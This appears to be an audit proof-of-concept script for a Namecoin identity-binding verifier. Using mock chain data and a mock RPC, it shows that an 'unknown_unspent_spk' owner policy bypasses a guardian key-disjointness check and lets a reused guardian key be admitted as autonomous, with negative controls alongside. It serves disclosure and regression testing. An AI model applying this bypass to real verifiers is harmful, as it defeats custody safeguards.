#!/usr/bin/env python3
"""PoC for F-16 (NEW-S3-01 + H3-05, Class I HIGH):
(a) Live ColdNamecoinObserver -> Tier1Verifier (NEW-S3-01):
    An unspent childhood OP_NAME_UPDATE multisig transfer on B_1 (id/w1)
    to P2WSH 2-of-3(gm1, gm2, gm3) causes live ColdNamecoinObserver._discover_name_lineages
    (tools/nc_rpc_adapter.py:1675) to emit {"kind": "unknown_unspent_spk", "spk_hex": ...}.
    _extract_policy_pubkeys (tools/seallink_verifier.py:5309-5333) returns set() for
    unknown_unspent_spk, bypassing SL-ORIG-011 emancipation key-disjointness when
    post-majority 0x0c emancipates to id/w2 (P2WPKH(gm1), reusing childhood guardian
    key gm1 -> ADMIT id/w2).
    Negative control: concrete ms_pol on u_1 refuses GUARDIAN_TRANSFER_PENDING.

(b) Unspent childhood 0x0c emancipation key-reuse & adapter split-brain (H3-05):
    (b1) Unspent childhood 0x0c to B_2 (unknown_unspent_spk 2-of-3(gm1,gm2,gm3))
         followed by post-majority 0x0c to B_3 (P2WPKH(gm1)) bypasses SL-ORIG-011
         (ADMIT id/w3, autonomous) vs concrete ms_pol neg-control GUARDIAN_TRANSFER_PENDING.
    (b2) Unspent 0x0c B_2 carrying link.grant diverges across adapters:
         Adapter A (concrete ms_pol) -> ADMIT id/w2 vs
         Adapter B (unknown_unspent_spk) -> REFUSE ORIGIN_STATUS_INCOMPLETE.
"""
import copy
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[5]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import nc_rpc_adapter as nca
import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
DER = sv.make_segwit_input("0" * 64, 0, sighash=0x01)["witness"][0]


def _h32(s: str) -> str:
    return sl.sha256(f"f16:{s}".encode()).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _kp(s: str) -> dict:
    sk = sl.deterministic_privkey(f"f16:{s}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "pol": {"kind": "key", "pk": pk33},
    }


def _mk_chain(tip_h: int = 750500, now: int = 1770000000, span: int = 3000) -> dict:
    blks = {_bh(h): h for h in range(tip_h - span, tip_h + 1)}
    bts = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - span, tip_h + 1)}
    fk = _kp("funder")
    ftx = _h32("fund")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": bts,
        "names": {},
        "txs": {
            ftx: {
                "block_hash": _bh(tip_h - span + 10),
                "block_time": bts[str(tip_h - span + 10)],
                "confirmed_height": tip_h - span + 10,
                "outputs": {"0": {"script_pubkey_hex": fk["spk"], "value_sat": 1000000}},
            }
        },
        "_ftx": ftx,
        "_fk": fk,
    }


def _wi(ch: dict, ptx=None, pv: int = 0, ki=None) -> dict:
    ptx = ptx or ch["_ftx"]
    ki = ki or ch["_fk"]
    return sv.make_segwit_input(
        ptx, pv, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["spk"]
    )


def _add_tx(ch: dict, txid: str, h: int, outs: dict, inputs=None, opret=None) -> None:
    o = copy.deepcopy(outs)
    if opret is not None and "0" not in o:
        o["0"] = {"script_pubkey_hex": opret, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_wi(ch)],
        "outputs": o,
    }


def _add_name(ch: dict, name: str, reg: dict, pol: dict, val: dict, fh: int = 748000, uh: int = 748100, first_only: bool = False) -> dict:
    rec = sv.make_name_history(
        name, reg, pol, val, first_height=fh, update_height=uh, first_only=first_only, firstupdate_self_funded=True
    )
    for u in rec["updates"]:
        u["block_hash"] = _bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"][name] = rec
    return rec


def _cv(ch: dict) -> sv.ChainView:
    return sv.ChainView({k: val for k, val in ch.items() if not k.startswith("_")})


def main() -> None:
    now = 1770000000
    base = _mk_chain(tip_h=750500, now=now)
    t_maj = base["block_times"]["749500"]  # majority reached at h=749500
    salt_m = _h32("sm")

    ki_o, ki_c = _kp("iss-o"), _kp("iss-c")
    kw = _kp("ward-init")
    kg_m1, kg_m2, kg_m3 = _kp("gm1"), _kp("gm2"), _kp("gm3")
    ms_pol = {"kind": "multisig", "m": 2, "pks": sorted([kg_m1["pk33"], kg_m2["pk33"], kg_m3["pk33"]])}
    ms_spk, _ = sl.compile_script_policy(ms_pol)

    kbs, kss, kd, ka, kc = _kp("bs"), _kp("ss"), _kp("disp"), _kp("arb"), _kp("chal")
    both_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    both_spk, both_ws = sl.compile_script_policy(both_pol)

    iss_reg = {"txid": _h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_rpin = {
        "name": "id/reg",
        "owner_policy": ki_o["pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_c["xonly"]]},
    }
    _add_name(base, "id/reg", iss_reg, ki_o["pol"], {"link": {"cred": ki_c["xonly"]}}, fh=748000, uh=748100)

    bs_tx, ss_tx, rs_tx, rcs_tx, vs_tx = _h32("bs"), _h32("ss"), _h32("rs"), _h32("rcs"), _h32("vs")
    for tid_s, spk_s in [
        (bs_tx, kbs["spk"]),
        (ss_tx, kss["spk"]),
        (rs_tx, both_spk.hex()),
        (rcs_tx, both_spk.hex()),
        (vs_tx, both_spk.hex()),
    ]:
        _add_tx(base, tid_s, 748200, {"0": {"script_pubkey_hex": spk_s, "value_sat": 1000}})

    qmap = {c: {"num": 1, "den": 1, "min": 1} for c in ("routine_read", "effect_grant", "contract_assent", "custody_change")}
    g_dum = _kp("gdum")
    g_dum_pin = {"name": "id/gd", "owner_policy": g_dum["pol"], "registration": {"txid": _h32("gd"), "vout": 0}}
    orig_p = {
        "binding_seal": {"script_policy": kbs["pol"], "txid": bs_tx, "vout": 0},
        "claims": {
            "intended_name": "id/w1",
            "intended_owner_policy": kw["pol"],
            "majority_commitment": sl.clause_commit(salt_m, {"majority_unix": t_maj}),
        },
        "genesis": GENESIS,
        "issuer": iss_rpin,
        "guardian_policy": {
            "appointment_delay_blocks": 10,
            "arbiter_pk": ka["pk33"],
            "challenger_pk": kc["pk33"],
            "disposer_pk": kd["pk33"],
            "quorums": qmap,
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": both_pol, "txid": rs_tx, "vout": 0},
            "slots": [
                {
                    "slot": 1,
                    "initial_guardian_commitment": sl.clause_commit(_h32("gs"), g_dum_pin),
                    "vacant_utxo": {"txid": vs_tx, "vout": 0},
                }
            ],
        },
        "name_recovery": {
            "mode": "dual_party_delayed",
            "disposer_pk": kd["pk33"],
            "arbiter_pk": ka["pk33"],
            "delay_blocks": 144,
            "recovery_seal": {"script_policy": both_pol, "txid": rcs_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": _h32("req"),
        "status_seal": {"script_policy": kss["pol"], "txid": ss_tx, "vout": 0},
        "subject_initial_key": kw["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [ki_c["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = _h32("oatx")
    _add_tx(base, orig_atx, 748300, {}, opret=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    b1_reg = {"txid": _h32("b1-fu"), "vout": 0}
    b1_obj = {
        "binding_mode": "initial",
        "genesis": GENESIS,
        "name": "id/w1",
        "network": "main",
        "origin_id": oid,
        "owner_policy": kw["pol"],
        "registration": b1_reg,
        "seq": 1,
        "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    bind_tx = _h32("btx")
    base["txs"][bs_tx]["outputs"]["0"]["spent_by_txid"] = bind_tx
    _add_tx(
        base,
        bind_tx,
        748500,
        {},
        inputs=[_wi(base, bs_tx, 0, kbs)],
        opret=sl.encode_opreturn(0x0C, b1_id, reg_txid_hex=b1_reg["txid"], reg_vout=0).hex(),
    )

    v = sv.Tier1Verifier(trusted_origin_issuer_pins=[iss_pin])

    # =========================================================================
    # Part (a) NEW-S3-01: Live ColdNamecoinObserver -> Tier1Verifier
    # Childhood OP_NAME_UPDATE transfer on id/w1 to UNSPENT 2-of-3(gm1,gm2,gm3)
    # -> post-majority 0x0c emancipation to id/w2 with REUSED key gm1!
    # =========================================================================
    ch_a = copy.deepcopy(base)
    w2_a_reg = {"txid": _h32("a-w2-fu"), "vout": 0}
    w2_a_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/w2",
        "network": "main",
        "next_recovery_policy": both_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kg_m1["pol"],  # REUSED childhood guardian key gm1!
        "registration": w2_a_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    rec_a_tx = _h32("rec-a")
    ch_a["txs"][rcs_tx]["outputs"]["0"]["spent_by_txid"] = rec_a_tx
    _add_tx(
        ch_a,
        rec_a_tx,
        749600,
        {"1": {"script_pubkey_hex": both_spk.hex(), "value_sat": 1000}},
        inputs=[
            {
                "prev_txid": rcs_tx,
                "prev_vout": 0,
                "script_sig_hex": "",
                "witness": ["", DER, DER, both_ws.hex()],
                "prevout_script_pubkey_hex": both_spk.hex(),
            }
        ],
        opret=sl.encode_opreturn(0x0C, sl.object_id(w2_a_obj), reg_txid_hex=w2_a_reg["txid"], reg_vout=0).hex(),
    )
    _add_name(ch_a, "id/w2", w2_a_reg, kg_m1["pol"], {"link": {"origin": oid}}, fh=749550, uh=749750)

    u0_b1_hex = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(kw["spk"]),
        name=b"id/w1",
        rand=b"\x11" * 20,
        value=sl.jcs_encode({"link": {"origin": oid}}),
    ).hex()
    u1_ms_hex = sl.encode_name_output("NAME_UPDATE", ms_spk, name=b"id/w1", value=b"{}").hex()
    t_new_b1, t_u0_b1, t_u1_b1 = _h32("b1-nn"), b1_reg["txid"], _h32("b1-xfer-ms")
    mock_txs = {
        t_new_b1: {
            "txid": t_new_b1,
            "blockhash": _bh(748350),
            "confirmations": 1000,
            "version": 0x7100,
            "vin": [],
            "vout": [
                {
                    "n": 0,
                    "value": 0.01,
                    "scriptPubKey": {
                        "hex": sl.encode_name_output("NAME_NEW", bytes.fromhex(kw["spk"]), hash20=b"\x22" * 20).hex()
                    },
                }
            ],
        },
        t_u0_b1: {
            "txid": t_u0_b1,
            "blockhash": _bh(748400),
            "confirmations": 950,
            "version": 0x7100,
            "vin": [{"txid": t_new_b1, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DER, kw["pk33"]]}],
            "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": u0_b1_hex}}],
        },
        t_u1_b1: {
            "txid": t_u1_b1,
            "blockhash": _bh(748600),
            "confirmations": 750,
            "version": 0x7100,
            "vin": [{"txid": t_u0_b1, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [DER, kw["pk33"]]}],
            "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": u1_ms_hex}}],
        },
    }

    def mock_rpc(method: str, *args):
        if method == "name_history":
            return [{"txid": t_u0_b1, "vout": 0, "height": 748400}, {"txid": t_u1_b1, "vout": 0, "height": 748600}]
        if method == "getrawtransaction":
            return mock_txs[args[0]]
        if method == "getblockheader":
            for h_k in (748350, 748400, 748600):
                if args[0] == _bh(h_k):
                    return {"height": h_k, "confirmations": 100, "mediantime": base["block_times"][str(h_k)]}
        if method == "getblockhash":
            return _bh(args[0])
        raise RuntimeError(f"Unexpected mock RPC call: {method} {args}")

    obs = nca.ColdNamecoinObserver(
        mock_rpc, [], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True
    )
    # policies_by_spk has ONLY kw (from origin/1) and gm1 (from id/w2), NOT ms_pol (different SPK)
    pols_by_spk = {kw["spk"]: kw["pol"], kg_m1["spk"]: kg_m1["pol"]}
    lins_b1 = obs._discover_name_lineages("id/w1", pols_by_spk, {}, {})
    u1_pol = lins_b1[0]["updates"][1]["owner_policy"]
    print(f"(a) LIVE ColdNamecoinObserver u_1 owner_policy: {u1_pol}")
    assert u1_pol == {"kind": "unknown_unspent_spk", "spk_hex": ms_spk.hex()}

    ch_a["names"]["id/w1"] = lins_b1[0]
    ob_a = {
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "name_binding_txid": bind_tx,
        "recovery_bindings": [w2_a_obj],
        "opened_majority_unix": t_maj,
        "majority_salt_hex": salt_m,
    }
    st_a, err_a = v.verify_origin_and_status(ob_a, _cv(ch_a))
    print(f"(a) EXPLOIT live adapter -> Tier1Verifier (gm1 reused): err={err_a}, cap={st_a['capacity']}, active={st_a['binding']['name']}")
    assert err_a is None and st_a["capacity"] == "autonomous" and st_a["binding"]["name"] == "id/w2"

    # Negative control (a): concrete ms_pol on u_1 catches reused gm1 -> GUARDIAN_TRANSFER_PENDING
    ch_a_neg = copy.deepcopy(ch_a)
    ch_a_neg["names"]["id/w1"]["updates"][1]["owner_policy"] = ms_pol
    st_a_neg, err_a_neg = v.verify_origin_and_status(ob_a, _cv(ch_a_neg))
    print(f"(a) NEG_CTRL concrete ms_pol on u_1: err={err_a_neg}, state={st_a_neg}")
    assert err_a_neg == "GUARDIAN_TRANSFER_PENDING" and st_a_neg is None

    # =========================================================================
    # Part (b) H3-05: Unspent childhood 0x0c emancipation key-reuse & adapter split-brain
    # =========================================================================
    ch_b = copy.deepcopy(base)
    _add_name(ch_b, "id/w1", b1_reg, kw["pol"], {"link": {"origin": oid}}, fh=748400, uh=748600)

    b2_reg = {"txid": _h32("b-w2-fu"), "vout": 0}
    b2_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/w2",
        "network": "main",
        "next_recovery_policy": both_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": ms_pol,
        "registration": b2_reg,
        "seq": 2,
        "supersedes_binding_id": b1_id,
        "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    rec1_tx = _h32("b-rec1")
    ch_b["txs"][rcs_tx]["outputs"]["0"]["spent_by_txid"] = rec1_tx
    _add_tx(
        ch_b,
        rec1_tx,
        749000,
        {"1": {"script_pubkey_hex": both_spk.hex(), "value_sat": 1000}},
        inputs=[
            {
                "prev_txid": rcs_tx,
                "prev_vout": 0,
                "script_sig_hex": "",
                "witness": ["", DER, DER, both_ws.hex()],
                "prevout_script_pubkey_hex": both_spk.hex(),
            }
        ],
        opret=sl.encode_opreturn(0x0C, b2_id, reg_txid_hex=b2_reg["txid"], reg_vout=0).hex(),
    )

    b3_reg = {"txid": _h32("b-w3-fu"), "vout": 0}
    b3_obj = {
        "binding_mode": "recovery",
        "genesis": GENESIS,
        "name": "id/w3",
        "network": "main",
        "next_recovery_policy": both_pol,
        "next_recovery_vout": 1,
        "origin_id": oid,
        "owner_policy": kg_m1["pol"],  # REUSED childhood guardian key gm1!
        "registration": b3_reg,
        "seq": 3,
        "supersedes_binding_id": b2_id,
        "type": "seallink-name-binding/1",
    }
    rec2_tx = _h32("b-rec2")
    ch_b["txs"][rec1_tx]["outputs"]["1"]["spent_by_txid"] = rec2_tx
    _add_tx(
        ch_b,
        rec2_tx,
        749600,
        {"1": {"script_pubkey_hex": both_spk.hex(), "value_sat": 1000}},
        inputs=[
            {
                "prev_txid": rec1_tx,
                "prev_vout": 1,
                "script_sig_hex": "",
                "witness": ["", DER, DER, both_ws.hex()],
                "prevout_script_pubkey_hex": both_spk.hex(),
            }
        ],
        opret=sl.encode_opreturn(0x0C, sl.object_id(b3_obj), reg_txid_hex=b3_reg["txid"], reg_vout=0).hex(),
    )
    _add_name(ch_b, "id/w3", b3_reg, kg_m1["pol"], {"link": {"origin": oid}}, fh=749550, uh=749750)

    ob_b1 = {
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "name_binding_txid": bind_tx,
        "recovery_bindings": [b3_obj],
        "opened_majority_unix": t_maj,
        "majority_salt_hex": salt_m,
    }

    # (b1) Negative control: resolved concrete ms_pol on unspent B_2 refuses GUARDIAN_TRANSFER_PENDING
    ch_b1_neg = copy.deepcopy(ch_b)
    _add_name(ch_b1_neg, "id/w2", b2_reg, ms_pol, {"link": {"origin": oid}}, fh=748900, first_only=True)
    st_b1_neg, err_b1_neg = v.verify_origin_and_status(ob_b1, _cv(ch_b1_neg))
    print(f"(b1) NEG_CTRL unspent childhood 0x0c with concrete ms_pol: err={err_b1_neg}")
    assert err_b1_neg == "GUARDIAN_TRANSFER_PENDING" and st_b1_neg is None

    # (b1) Exploit: unknown_unspent_spk on unspent childhood 0x0c B_2 bypasses SL-ORIG-011 -> ADMIT autonomous id/w3
    ch_b1_exp = copy.deepcopy(ch_b1_neg)
    ch_b1_exp["names"]["id/w2"]["updates"][0]["owner_policy"] = {
        "kind": "unknown_unspent_spk",
        "spk_hex": ms_spk.hex(),
    }
    st_b1_exp, err_b1_exp = v.verify_origin_and_status(ob_b1, _cv(ch_b1_exp))
    print(f"(b1) EXPLOIT unspent childhood 0x0c unknown_unspent_spk: err={err_b1_exp}, cap={st_b1_exp['capacity']}, active={st_b1_exp['binding']['name']}")
    assert err_b1_exp is None and st_b1_exp["capacity"] == "autonomous" and st_b1_exp["binding"]["name"] == "id/w3"

    # (b2) Adapter split-brain on unspent 0x0c B_2 carrying link.grant
    ch_b2_a = copy.deepcopy(ch_b1_neg)
    ch_b2_a["txs"][rec1_tx]["outputs"]["1"].pop("spent_by_txid", None)
    ch_b2_a["txs"].pop(rec2_tx, None)
    kg_role = _kp("b2-grant")
    _add_name(ch_b2_a, "id/w2", b2_reg, ms_pol, {"link": {"origin": oid, "grant": kg_role["xonly"]}}, fh=748900, first_only=True)
    ob_b2 = {
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "name_binding_txid": bind_tx,
        "recovery_bindings": [b2_obj],
        "opened_majority_unix": t_maj,
        "majority_salt_hex": salt_m,
    }
    st_b2_a, err_b2_a = v.verify_origin_and_status(ob_b2, _cv(ch_b2_a), at_height=749200, at_time=base["block_times"]["749200"])

    ch_b2_b = copy.deepcopy(ch_b2_a)
    ch_b2_b["names"]["id/w2"]["updates"][0]["owner_policy"] = {
        "kind": "unknown_unspent_spk",
        "spk_hex": ms_spk.hex(),
    }
    st_b2_b, err_b2_b = v.verify_origin_and_status(ob_b2, _cv(ch_b2_b), at_height=749200, at_time=base["block_times"]["749200"])
    print(f"(b2) ADAPTER SPLIT-BRAIN unspent 0x0c with link.grant: AdapterA=({err_b2_a}, {st_b2_a['binding']['name']}) vs AdapterB=({err_b2_b}, {st_b2_b})")
    assert err_b2_a is None and st_b2_a["binding"]["name"] == "id/w2"
    assert err_b2_b == "ORIGIN_STATUS_INCOMPLETE" and st_b2_b is None

    print("PASS: poc_16_emancipation_unknown_spk_bypass")


if __name__ == "__main__":
    main()
